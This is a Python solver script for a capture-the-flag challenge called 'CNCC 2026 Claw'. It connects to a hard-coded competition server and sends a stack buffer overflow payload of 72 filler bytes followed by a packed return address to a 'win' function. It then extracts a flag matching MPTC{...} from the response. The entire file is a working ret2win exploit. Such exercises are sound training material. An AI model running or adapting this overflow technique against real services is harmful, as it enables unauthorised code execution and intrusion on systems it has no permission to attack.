#!/usr/bin/env python3
import argparse
import re
import socket
import struct


DEFAULT_HOST = "56.10.9.206"
DEFAULT_PORT = 1330
OFFSET = 72
WIN_ADDRESS = 0x401A33
FLAG_RE = re.compile(rb"(MPTC\{[^}]+\})")


def recv_until(sock, marker):
    data = b""
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data


def main():
    parser = argparse.ArgumentParser(description="Solve CNCC 2026 Claw")
    parser.add_argument("--host", default=DEFAULT_HOST)
    parser.add_argument("--port", type=int, default=DEFAULT_PORT)
    args = parser.parse_args()

    payload = b"A" * OFFSET + struct.pack("<Q", WIN_ADDRESS)

    with socket.create_connection((args.host, args.port), timeout=5) as sock:
        recv_until(sock, b"> ")
        sock.sendall(payload + b"\n")
        try:
            sock.shutdown(socket.SHUT_WR)
        except OSError:
            pass

        response = b""
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            response += chunk

    match = FLAG_RE.search(response)
    if match:
        print(f"[+] FLAG: {match.group(0).decode()}")
    else:
        print(response.decode("latin1", errors="replace"))
        raise SystemExit("[-] Flag not found")


if __name__ == "__main__":
    main()
